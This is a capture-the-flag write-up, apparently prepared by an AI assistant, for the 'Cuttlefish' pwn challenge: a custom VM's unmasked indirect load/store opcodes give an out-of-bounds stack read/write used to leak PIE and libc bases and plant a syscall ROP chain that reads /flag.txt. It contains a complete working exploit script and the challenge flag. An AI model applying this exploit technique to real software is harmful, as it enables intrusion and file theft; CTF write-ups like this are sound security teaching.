# Pwn

## 1. Cuttlefish

### Challenge Description

> A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server.
>
> `nc 20.207.193.56 9103`

**Category:** Pwn / Reverse Engineering
**Points:** 100
**Author:** `devjr`

**Provided Resources:**
- `cuttlefish-handout.tar.gz` (1.1 MB) — contained the VM binary and matching libc
- Challenge service: `nc 20.207.193.56 9103`

### Solution

#### Challenge Overview

The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allows limited interaction via the VM's own `READ`/`PRINT` opcodes. The objective was to read `/flag.txt` on the remote host and exfiltrate its contents through the socket.

#### Tools Used

- Python 3
- `pwntools`
- Custom VM bytecode assembler (`asm.py`, written for this challenge)
- Custom exploit driver (`remote_exploit.py`, written for this challenge)

#### Initial Observations

Inspection of the VM binary from the handout showed two pairs of memory-access opcodes:

- `LOAD` (`0x20`) / `STORE` (`0x21`) — operate on a memory index that is explicitly masked to 5 bits (`mem_idx & 0x1f`) before use, restricting them to a small, safe scratch region.
- `LOAD_IND` (`0x30`) / `STORE_IND` (`0x31`) — compute the target address as `mem_base + regs[idx_reg] * 8`, using the *unmasked* value of a VM register as the index.

Since the index register for `LOAD_IND`/`STORE_IND` is fully attacker-controlled (set via `LOAD_IMM`), this is a classic unchecked-index out-of-bounds read/write primitive relative to the VM's own stack frame.

#### Technical Analysis

Because `LOAD_IND`/`STORE_IND` never mask or bounds-check the index, an index value can be chosen to walk arbitrarily far past the VM's small on-stack memory array — up through the VM function's own saved registers, past the stack canary slot (without touching it), into the saved return address, and beyond into the caller's (`main`'s) stack frame.

This gives two capabilities with no need to defeat the stack canary or trigger a traditional buffer overflow:

1. **Arbitrary stack read**, used to leak:
   - A stack slot holding the address of `main()`, which gives the PIE base.
   - A stack slot holding `__libc_start_main`'s saved return address, which gives the libc base.
2. **Arbitrary stack write**, used to overwrite the saved return address (and a run of slots beyond it) with a ROP chain built once the libc base is known.

The ROP chain was built entirely from `syscall`-capable libc gadgets (`pop rdi`, `pop rsi`, `pop rdx/rbx`, `pop rax`, `syscall; ret`, plus an `xchg edi, eax; ret` to move a file descriptor returned in `eax` into `edi` for the next syscall), since the service's seccomp filter whitelisted raw syscalls rather than library calls. On return from the VM function, execution falls directly into this chain.

#### Solution Walkthrough

1. **Identify the vulnerable opcodes.** Comparing `LOAD`/`STORE` against `LOAD_IND`/`STORE_IND` in the VM binary showed the former masking the index to 5 bits and the latter using it unmasked — an out-of-bounds indirect read/write relative to the VM's stack frame.

2. **Build a bytecode assembler (`asm.py`)** exposing each VM opcode as a Python helper (`LOAD_IMM`, `MOV`, `ADD`, `SUB`, `XOR`, `LOAD`, `STORE`, `LOAD_IND`, `STORE_IND`, `PRINT`, `READ`), to construct raw VM bytecode programs.

3. **Leak PIE and libc base addresses.** Two fixed stack slot indices (relative to the VM's own frame) were found to hold, respectively, the address of `main()` and the saved return address inside `__libc_start_main`. The exploit program used `LOAD_IMM` to set the index register to each slot, then `LOAD_IND` + `PRINT` to leak the raw pointer values:

   ```python
   for idx in (BIN_LEAK_IDX, LIBC_LEAK_IDX):
       prog += LOAD_IMM(0, idx)
       prog += LOAD_IND(1, 0)
       prog += PRINT(1)
   ```

   Output from the live run:
   ```
   [*] bin_base  = 0x5fcc094a4000
   [*] libc_base = 0x74e45dbb8000
   ```
   (computed by subtracting the known fixed offsets `0x14c3` and `0x29d90` from the two leaked values).

4. **Overwrite the saved return address with a ROP chain.** A second bytecode block used `READ` (to pull 8-byte chain values in over the socket) followed by `STORE_IND` to write each value into consecutive stack slots starting at the saved return address:

   ```python
   for i in range(n_slots):
       idx = RETADDR_IDX + i
       prog += LOAD_IMM(0, idx)
       prog += READ(1)
       prog += STORE_IND(0, 1)
   ```

5. **Construct the raw-syscall ROP chain** once `libc_base` (and hence all gadget addresses) was known, using only gadgets available in the handout libc:

   | Gadget | Purpose |
   |---|---|
   | `pop rdi; ret` | load syscall arg 1 |
   | `pop rsi; ret` | load syscall arg 2 |
   | `pop rdx, rbx; ret` | load syscall arg 3 |
   | `pop rax; ret` | load syscall number |
   | `syscall; ret` | invoke syscall |
   | `xchg edi, eax; ret` | move returned fd from `eax` into `edi` |

   Chain logic:
   - `read(0, path_addr, 0x20)` — read the filename (`/flag.txt`) from the socket into a fixed address in the binary's writable `.bss`.
   - `open(path_addr, 0, 2)` → `xchg edi, eax` to carry the returned fd forward.
   - `read(fd, buf_addr, 0x200)` — read the flag file contents into a second `.bss` buffer.
   - `write(1, buf_addr, 0x200)` — write the contents back out to the socket.
   - `exit(0)`.

6. **Send the filename and capture the output.** After sending the ROP chain, the exploit sent the literal path `/flag.txt` (null-padded to 0x20 bytes) and read back the socket output.

#### Solution Script / Proof of Concept

**`asm.py`** — VM bytecode assembler:

```python
import struct

def LOAD_IMM(dest, imm):
    return bytes([0x10, dest & 7]) + struct.pack('<Q', imm & 0xFFFFFFFFFFFFFFFF)

def MOV(dest, src):
    return bytes([0x11, dest & 7, src & 7])

def ADD(dest, src2):
    return bytes([0x12, dest & 7, src2 & 7])

def SUB(dest, src2):
    return bytes([0x13, dest & 7, src2 & 7])

def XOR(dest, src2):
    return bytes([0x14, dest & 7, src2 & 7])

def LOAD(dest, mem_idx):
    return bytes([0x20, dest & 7, mem_idx & 0x1f])

def STORE(mem_idx, src):
    return bytes([0x21, mem_idx & 0x1f, src & 7])

def LOAD_IND(dest, idx_reg):
    return bytes([0x30, dest & 7, idx_reg & 7])

def STORE_IND(idx_reg, src_reg):
    return bytes([0x31, idx_reg & 7, src_reg & 7])

def PRINT(reg):
    return bytes([0x40, reg & 7])

def READ(reg):
    return bytes([0x41, reg & 7])
```

**`remote_exploit.py`** — full exploit driver:

```python
import sys, struct, time
sys.path.insert(0,'.')
from asm import *
from pwn import *

context.log_level = 'info'

POP_RDI     = 0x2a3e5
POP_RSI     = 0x2be51
POP_RDX_RBX = 0x90399
POP_RAX     = 0x45e40
SYSCALL_RET = 0x91206
XCHG_EDI_EAX = 0x164e3e

BIN_LEAK_IDX  = 38
LIBC_LEAK_IDX = 45
RETADDR_IDX   = 39

def build_program():
    prog = b''
    for idx in (BIN_LEAK_IDX, LIBC_LEAK_IDX):
        prog += LOAD_IMM(0, idx)
        prog += LOAD_IND(1, 0)
        prog += PRINT(1)
    n_slots = 44
    for i in range(n_slots):
        idx = RETADDR_IDX + i
        prog += LOAD_IMM(0, idx)
        prog += READ(1)
        prog += STORE_IND(0, 1)
    return prog, n_slots

def main():
    prog, n_slots = build_program()
    assert len(prog) <= 2048, len(prog)

    p = remote('20.207.193.56', 9103)

    p.send(struct.pack('<I', len(prog)))
    p.send(prog)

    p.recvuntil(b'ink loaded. running.\n')

    bin_leak  = struct.unpack('<Q', p.recvn(8))[0]
    libc_leak = struct.unpack('<Q', p.recvn(8))[0]

    bin_base  = bin_leak  - 0x14c3
    libc_base = libc_leak - 0x29d90
    log.info("bin_base  = %#x", bin_base)
    log.info("libc_base = %#x", libc_base)

    pop_rdi     = libc_base + POP_RDI
    pop_rsi     = libc_base + POP_RSI
    pop_rdx_rbx = libc_base + POP_RDX_RBX
    pop_rax     = libc_base + POP_RAX
    syscall_ret = libc_base + SYSCALL_RET
    xchg_edi_eax = libc_base + XCHG_EDI_EAX

    path_addr = bin_base + 0x4100
    buf_addr  = bin_base + 0x4300

    def blk(rdi, rsi, rdx, rbx, rax):
        return [pop_rdi, rdi, pop_rsi, rsi, pop_rdx_rbx, rdx, rbx, pop_rax, rax, syscall_ret]

    chain = []
    chain += blk(0, path_addr, 0x20, 0, 0)
    chain += blk(path_addr, 0, 0, 0, 2)
    chain += [xchg_edi_eax]
    chain += [pop_rsi, buf_addr, pop_rdx_rbx, 0x200, 0, pop_rax, 0, syscall_ret]
    chain += blk(1, buf_addr, 0x200, 0, 1)
    chain += [pop_rdi, 0, pop_rax, 60, syscall_ret]

    assert len(chain) == n_slots, (len(chain), n_slots)

    blob = b''.join(struct.pack('<Q', v & 0xFFFFFFFFFFFFFFFF) for v in chain)
    p.send(blob)

    path = b'/flag.txt\x00'.ljust(0x20, b'\x00')
    p.send(path)

    time.sleep(1.0)
    data = p.recvrepeat(3)
    sys.stdout.buffer.write(data)
    print()
    p.close()

if __name__ == '__main__':
    main()
```

#### Result

Running the exploit against the live service produced the leaked base addresses followed by the flag content, written out by the final `write()` syscall in the ROP chain:

```
$ python3 remote_exploit.py
[+] Opening connection to 20.207.193.56 on port 9103: Done
[*] bin_base  = 0x5fcc094a4000
[*] libc_base = 0x74e45dbb8000
BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}

[*] Closed connection to 20.207.193.56 port 9103
```

**Flag:**

`BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}`

---

## Challenge Recovery Summary

| Challenge Name | Category | Recovery Status | Flag Available | Evidence Available |
|---|---|---|---|---|
| Cuttlefish | Pwn / Reverse Engineering | Solved — Complete Documentation | Yes | Yes (terminal output) |

## Missing Information

- No other challenges from the BYPASS CTF 2026 Online Round appear in this conversation. If your team solved additional challenges using other tools or sessions, those would need to be supplied separately (pasted transcripts, scripts, or outputs) to be incorporated into a combined team submission.
- The reference document "BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf" mentioned as a formatting reference was not actually available in this conversation, so this writeup's structure follows the format specified in your instructions directly rather than a prior year's document.
- No additional screenshots beyond the terminal text output shown above were present in this conversation.
